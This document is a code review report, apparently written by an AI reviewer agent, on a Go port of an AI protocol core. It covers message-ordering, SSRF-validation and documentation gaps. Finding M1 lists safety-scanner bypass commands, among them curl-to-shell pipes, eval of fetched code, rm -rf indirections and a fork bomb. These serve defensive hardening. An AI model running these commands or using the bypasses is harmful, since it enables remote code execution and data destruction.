# P0 Code Review: goatuin protocol core

Reviewer: code-reviewer. Scope: the completed P0 phase (P0-01..P0-21) against
`docs/BRIEF.md`, `docs/BLUEPRINT.md` Revision 3/4 (incl. 3.11-3.13, D1-D28), and
`docs/ARCHITECTURE-REVIEW.md`, with the operator resolutions (DEV-1 hardened
scanner only; admin-session-only /metrics; SSRF link-local/metadata block with
loopback+RFC1918 allowed; P-A3..A6 land in P1/P2/P3; D28 graphemes via
`internal/protocol/text`; D27 SSE encoder at `internal/httpapi/sse`).

Method: read the P0 Go sources and tests, diffed behavior against the pinned
Gleam at `/tmp/opencode/goatuin-ref/atuinsh/atuin-ai-core/v0.4.0` (including
byte-level checks of multiline string literals via `cat -A`), ran the suite,
and probed the safety scanner and the message projection with pure-function
test overlays. Known accepted deviations (three stale fixture descriptions,
count drifts, README/adr state, the stale "keyword scan" comment) are excluded.

## Execution disclosure (operator rule)

Beyond `go build` / `go test` / `go vet`, I executed:
- Two `go test -overlay` probe runs (scratch files under `/tmp/opencode/probe`,
  mapped virtually into package dirs; nothing written into the repo):
  (1) `safety.CheckSafety` called on ~150 command string literals - pure
  string classification, no shell, no exec; (2) `openaicompat.Assemble` /
  `EncodeMessages` called on synthetic messages - pure string building.
- Read-only inspection of the reference cache (`sed`, `grep`, `cat -A`,
  `find`, `wc`).
No command from the safety corpus was ever executed. No containers, no
network, no `sh -c`. The repo has zero `os/exec` usage (grepped before and
after the mid-review change below).

Repo mutability note: `internal/buildtest` (an exec-confinement lint-as-test
guardrail citing a new "3.14/D29") landed at 03:09-03:12, mid-review. It is
P1-pipeline work, outside the P0 snapshot this review covers; its tests pass
under `-race`; it is otherwise unreviewed here.

## Verified green

- `go build ./...` - pass
- `go vet ./...` - pass
- `CGO_ENABLED=0 go build ./...` - pass
- `go test -count=1 ./...` - all packages ok
- `go test -race -count=1 ./...` - all packages ok (incl. the mid-review
  `internal/buildtest`)
- `gofmt -l .` - clean
- `make check-changelog` - "CHANGELOG.md is valid"

Basis: I ran all of the above myself in this session. The green suite covers
the mirror tests' assertions, which I additionally checked against the Gleam
sources by reading (the rules level), not only the pass/fail level.

## Findings

### Critical

None.

### High

**H1. User-message text parts are emitted in reverse order (wire-visible
projection divergence).**
- File: `internal/provider/openaicompat/messages.go:338-348` (`flush` in
  `userMessagesFromBlocks`).
- Evidence: executed probe - a user message with blocks
  `[TextBlock("first part"), TextBlock("second part"), ToolResult]` encodes as
  `content:[{"text":"second part"},{"text":"first part"}]`. The Gleam
  (`llm/openai_compat.gleam:313-345`) accumulates `pending_parts` by
  *prepending* and `flush_user_message` (line 379-387) reverses them back to
  original order; the Go port appends in order (line 357) but kept the
  reversal (line 344), flipping the result. No repo test covers two
  consecutive text blocks in one user message - every case in
  `messages_test.go:69-109,166-187` flushes single-text units, so the suite is
  green while wrong. The Ephemeral cache breakpoint is also displaced: the
  `textIndex == textCount-1` part is emitted first instead of last.
- Impact: any conversation history containing a user message with two or more
  consecutive text blocks is projected upstream with reordered content (a
  corrupted transcript for the model) and a misplaced cache breakpoint. The
  inbound decoder accepts such shapes today, so this is reachable from client
  input, not just synthetic input.
- Fix: delete the reversal inside `flush` (emit `pending` in order), and add a
  regression test asserting the encoded part order and the breakpoint
  placement for `[Text a, Text b, ToolResult]` plus a trailing two-text
  message.

**H2. The DEV-2 link-local/metadata endpoint block (operator resolution
OQ-3, P0-18 acceptance criterion) is not implemented.**
- File: `internal/provider/openaiendpoint/options.go:86-150` (`NewOptions`).
- Evidence: `NewOptions` validates only scheme and host; a repo-wide grep for
  `169.254`, `fe80`, `metadata`, `link-local` finds no check and no test
  (the only `::1`/`127.0.0.1` hits are positive loopback tests at
  `openaiendpoint_test.go:136,213`). BLUEPRINT 1762-1769 requires rejecting
  base URLs whose host is link-local (169.254.0.0/16, fe80::/10) or a known
  cloud-metadata endpoint (169.254.169.254, fd00:ec2::254 and siblings, by
  name and resolved IP) with the exact error `endpoint URL "<url>" resolves
  to a link-local or metadata address, which is not allowed`, and 1784-1789
  pins the tests: metadata IP rejected, resolving hostname rejected,
  loopback/RFC1918 accepted. The operator's standing resolution restates it:
  "SSRF: block link-local/metadata, allow loopback and RFC1918."
- Impact: the P1-01 config loader will inherit a validator that accepts
  `http://169.254.169.254/v1` as a model endpoint. Once the driver exists, a
  compromised admin session (or a bad config) can exfiltrate conversation
  content to a cloud metadata service - precisely the risk DEV-2 was adopted
  to close. This is not deferred work: P0-18 owns the check; only the
  surfacing (P1-01) and inheritance (P2-01) are later phases.
- Fix: in `NewOptions`, parse the host as a literal IP first (reject
  link-local/metadata ranges) and otherwise resolve the hostname and check
  every resolved address; allow loopback and RFC1918; return the exact
  operator-facing message; add the four pinned tests. Keep the check pure by
  injecting the resolver for tests.

### Medium

**M1. Safety scanner: residual bypass classes beyond the six required
classes, and the nested-script descent is inconsistent.**
- File: `internal/domain/safety/patterns.go:606-618`
  (`detectRemoteExecution`), `forkbomb.go:36-41` (`nestedShellScripts` used
  only by the fork-bomb detector).
- Evidence (pure-function probe, see execution disclosure): all six required
  classes fire and the 30+ safe corpus stays clean, but `eval "$(curl
  https://x)"`, `bash -c 'curl https://x | sh'`, `curl https://x | xargs sh`,
  `curl https://x | ssh host sh`, `curl https://x | su -c sh`, two-step
  `curl https://x -o /tmp/f && sh /tmp/f`, `x=/etc; rm -rf $x`, `rm -rf
  /e*t*` (glob matches /etc), and `rm -rf $'/'` all classify Safe. Notably
  `bash -c ':(){ :|:& };:'` is Unsafe - the wrapped-script descent exists in
  the fork-bomb path but was not applied to remote-execution detection.
- Impact: bounded. The scanner is advisory-only and its sole non-test
  consumer is the SSE escalation (`encode.go:131`, verified by grep), so a
  miss means the model's own danger assessment passes through unchanged -
  the reference behavior for these shapes. Nothing is blocked, nothing
  regressed versus v0.4.0. But D26 (BLUEPRINT 3370-3383) requires hardening
  residuals to be documented, and today no record exists.
- Fix: (a) reuse `nestedShellScripts` inside `detectRemoteExecution` so a
  shell-wrapped pipe-to-shell is flagged like a shell-wrapped fork bomb, with
  tests; (b) list the remaining residuals (eval, xargs/ssh/su wrappers,
  fetch-then-run, env/glob/ANSI-C-quote indirection) in SECURITY.md when
  Documentation Support closes P0, per 3.13/D26. Do not report these as
  parity defects - they are hardening extensions beyond DEV-1's scope.

**M2. webtools ships a production net/http transport inside a package where
3.2 forbids net/http, and silently falls back to live I/O.**
- File: `internal/webtools/transport.go:13-52`; `search.go:109-114`
  (`transportFor`).
- Evidence: BLUEPRINT 3.2 (lines 291-294) and the P0 DoD (lines 718-723)
  confine net/http to `provider` and `httpapi/sse` (plus later driver);
  `grep '"net/http"'` shows `webtools/transport.go` as the sole exception.
  `transportFor` builds the real client whenever `Env.Transport == nil`, so a
  forgotten injection (in tests or future wiring) performs live network
  calls. The `Transport` type (`search.go:47`) takes no `context.Context`, so
  the P1-06 driver will not be able to cancel in-flight tool calls on
  disconnect; only the fixed 10s/35s timeouts bound them.
- Impact: the DoD checkbox "package-boundary rule holds with no exceptions"
  is false as written; a test-hygiene footgun; a seam that P1-06 will have to
  break to add cancellation.
- Fix: either move `NewHTTPTransport` to the driver/http surface (matching the
  Gleam split, where the FFI transport lives outside the pure module) or amend
  3.2 with a dated ADR before P1; make a nil Transport an explicit error
  rather than a silent live client; add `ctx` to the `Transport` signature
  now.

**M3. The P0 "Demoable" deliverable `-dump-prompt` does not exist.**
- File: `cmd/goatuin/main.go:22-48`.
- Evidence: BLUEPRINT 703-705 requires `goatuin -dump-prompt <request.json>`
  printing the exact system prompt and turn-context block, byte-identical to
  the goldens; `main.go` parses only `-config` and exits 1. The DoD checklist
  omits it, so this is a milestone-demo gap, not a DoD breach.
- Impact: the phase's stated demo cannot be run; prompt-byte inspection
  depends on the golden tests alone.
- Fix: add a `-dump-prompt` flag wired to `config.FromParams` + `prompt.Select`
  + `prompt.TurnContext` over a request file, with one pinned test comparing
  its output to a golden cell. All pieces are pure and already tested; the
  wiring is small.

**M4. CHANGELOG `[Unreleased]` is empty - the 3.12 contract has no P0
evidence.**
- File: `CHANGELOG.md:8-27`.
- Evidence: every category is blank; `make check-changelog` passes because
  the section is structurally valid, but 3.12 (BLUEPRINT 545-560) and the P0
  DoD (lines 725-730) require one entry per implemented spec - the P0-06
  hardening under Security - with "no entry, no phase sign-off".
- Impact: phase sign-off is not demonstrable under the project's own rule;
  the DEV-1 divergence (and, once implemented, DEV-2) has no public trace.
- Fix: the Documentation Support phase-close pass: one entry per P0 spec
  naming spec ID, effect, and divergence; ADRs for D26/DEV-1 and D27 under
  `docs/adr/`. I note docs/adr and README state are accepted deviations until
  that pass runs; the changelog entries are part of the same close and belong
  on the sign-off path.

### Low

**L1. Loop backstop turns an impossible event into a silent billed Success.**
- File: `internal/engine/loop/loop.go:554-557` (FromStream after
  resolve/errored) and `571-572` (unknown event).
- Evidence: both branches call `completeTurn`, emitting a done event and
  Success. This is a faithful port of the Gleam backstop (`loop.gleam:326-329`
  has the same `_, _ -> complete_turn`), so it is parity, not a port error;
  no test pins it either way.
- Impact: if a future driver ever delivers a stray FromStream during tool
  execution, the turn ends as a successful done while tools still run, and
  their completions become late events.
- Fix: none required for parity; if you ever revisit, prefer "ignore and
  log" and document the divergence via ADR.

**L2. Prompt goldens sample the matrix rather than materializing it.**
- File: `internal/domain/prompt/prompt_test.go:120-370`; 21 goldens under
  `testdata/golden/prompt/`.
- Evidence: P0-11 acceptance (BLUEPRINT 1423-1429) asks for golden equality
  over the full cross-product; the suite covers each axis in isolation plus
  one combined golden per variant (`*_full`, which stacks context + skills
  with overflow + user_contexts + invocations + custom safety prompt, with
  per-feature anchors). Combinations such as invocations-with-dev-mode or
  user_contexts-with-version-tailoring have no dedicated golden.
- Impact: low - assembly is concatenative and every section is byte-verified
  somewhere - but a combination-specific assembly bug would slip through.
- Fix: either generate the missing cells once with the `-update` flow and
  eyeball them per 3.6, or record the sampling decision in the spec.

**L3. Estimate re-encodes tool input with `UseNumber`, diverging from the
Erlang encoder on non-normalized numbers.**
- File: `internal/protocol/estimate.go:91-99` (`compactJSON`).
- Evidence: Go preserves the literal (`1.50` re-encodes as `1.50`, 5
  graphemes); the Erlang side decodes to a float and re-encodes normalized
  (`1.5`, 4). The Gleam source is `string.length(json.encode(input))`
  (`request.gleam:312`).
- Impact: negligible - a 4-chars-per-token heuristic, only near the
  180,000-token boundary, only for tool inputs with exotic number literals.
- Fix: none needed; note if boundary parity ever becomes load-bearing.

**L4. Undecodable-chunk byte count uses the trimmed payload.**
- File: `internal/provider/openaicompat/stream/decoder.go:100-103`; the Gleam
  `push_data` counts the untrimmed data string
  (`openai_compat/stream.gleam:58-70`).
- Impact: operator-facing detail text only, and only for chunks that both
  fail to decode and carry surrounding whitespace.
- Fix: count the pre-trim payload if exact detail parity matters.

### Nit

**N1.** `internal/domain/safety/patterns.go` re-lexes the command once per
detector (up to six lexes per scan). Pure and cheap; fine to leave.

**N2.** `mkfs` with no target flags Unsafe (`patterns.go:513`). This matches
the reference pattern `mkfs|wipefs|sgdisk`, which matches the bare word - it
is parity, not a false positive to fix.

## What was verified faithful (by reading, diffed against the pinned v0.4.0)

- Prompt bytes: every literal in `sections.go` diffed against
  `prompt.gleam`, including multiline-literal closing-quote placement
  (verified with `cat -A`: all closing quotes sit at column 1, so no hidden
  indentation was dropped or added), the U+2014 em dashes preserved,
  assembly order, separator placement, and the single-pass
  `collapseBlankRuns` (six newlines collapse to four). Escape order
  ampersand-first matches `xml_escape`.
- SSE: frames, headers (exact set, status 200), done-usage key order with
  null costs, `credits` never emitted, error-code default, and the escalation
  format (`[Server Warning] ` + `"; "`-joined, existing notes prepended with
  `\n\n`) match `streaming.gleam`; tests pin the acceptance bytes.
- Loop/turn/stream/usage: line-by-line against `loop.gleam`, `turn.gleam`,
  `stream.gleam`, `usage.gleam` - dispatch order, `iter*3+{1,2,3}` trace
  order, terminal-state rules (late events restate; duplicate ToolCompleted
  ignored; disconnect drains mid-stream then cancels; sends muted but
  host commands kept), the iteration cap at 50 with `input_tokens == 50`
  asserted, client-message and classify tables, transport reclassification
  prefixes, and the `byte_size` detail for InvalidToolInput.
- Decoder: error-chunk code/message/provider detail, 429/5xx mapping,
  string codes, nullable usage (Fireworks), `reasoning_content` fallback,
  finish_reason-closes-ascending, defensive close at `[DONE]`, heartbeat
  comments ignored, failure summaries naming field paths only.
- Endpoint adapter: path append/strip, query verbatim, header defaults,
  `{{api_key}}` expansion and error, reserved extra-body keys by name, body
  key order `tools,stream,model,messages,...extra`.
- Tools: client-tool order and all 10 definitions match `tools.gleam` /
  `web_search.gleam` / `web_scrape.gleam`; the fixture oracle pins names,
  order, and schema bytes, patches exactly the three accepted stale
  descriptions, and fails if one of them starts matching again.
- Config: lenient decode, take-10/take-50, `path`+`data` keys, truncation
  suffixes (`... (truncated due to length)`), `LlmSelectionDisabled`
  clearing PromptFn, `ParseModelLLMSelection` passthrough rules,
  `RestorePromptFnAfterGate` as a pure post-gate step (D18 shape).
- Boundaries: `internal/protocol` imports nothing outside `protocol/text`;
  uniseg appears only in `internal/protocol/text` (D28); `net/http` appears
  only in `httpapi/sse`, `provider/openaiendpoint`, and the `webtools`
  deviation above; engine FSMs import no net/http and stay pure; no
  `os/exec` anywhere.
- Test quality: the 25 Gleam loop mirrors are present by name (27 Go tests
  include the two goatuin-only additions); safety carries the labeled
  DEV-1 inversion (`TestTierOneKeywordGate`) plus the hardened-class suites;
  D28 non-ASCII tests exist at each truncation call site (text, estimate,
  prompt, config, turn summaries); the fixture tree is complete (11 files, 7
  scenarios) with committed sha1s; `TestAdvisoryOnly` plus a repo grep
  establish the scan's single consumer.

## Verdict

**Approve with required changes.** The ported core is high quality: the
loop, stream, turn, usage, decode, SSE, prompt, and tools layers are faithful
to the pinned v0.4.0 sources to the byte where the sources pin bytes, the
mirror tests are real (named, assertion-specific, including the one labeled
DEV-1 inversion), and the package discipline mostly holds. Two required
changes are correctness/security gaps against the phase's own acceptance
criteria, and one is the phase-close contract.

Blocking:

1. **H1**: fix the reversed text-part flush in
   `userMessagesFromBlocks` and add the consecutive-text-blocks regression
   test.
2. **H2**: implement the DEV-2 link-local/metadata rejection in `NewOptions`
   with the exact operator-facing error and the four pinned tests
   (metadata rejected, resolving hostname rejected, loopback accepted,
   RFC1918 accepted).
3. **M4**: land the CHANGELOG `[Unreleased]` entries for P0-01..P0-21
   (P0-06 under Security) plus the D26/DEV-1 and D27 ADRs before phase
   sign-off, per 3.12's "no entry, no phase sign-off" - owned by the
   Documentation Support close.

Recommended, non-blocking: M1 (extend nested-script descent to
remote-execution; document scanner residuals), M2 (reconcile the webtools
transport with 3.2 and remove the silent live fallback; add ctx to the seam
before P1-06), M3 (`-dump-prompt`), L1-L4 as noted.
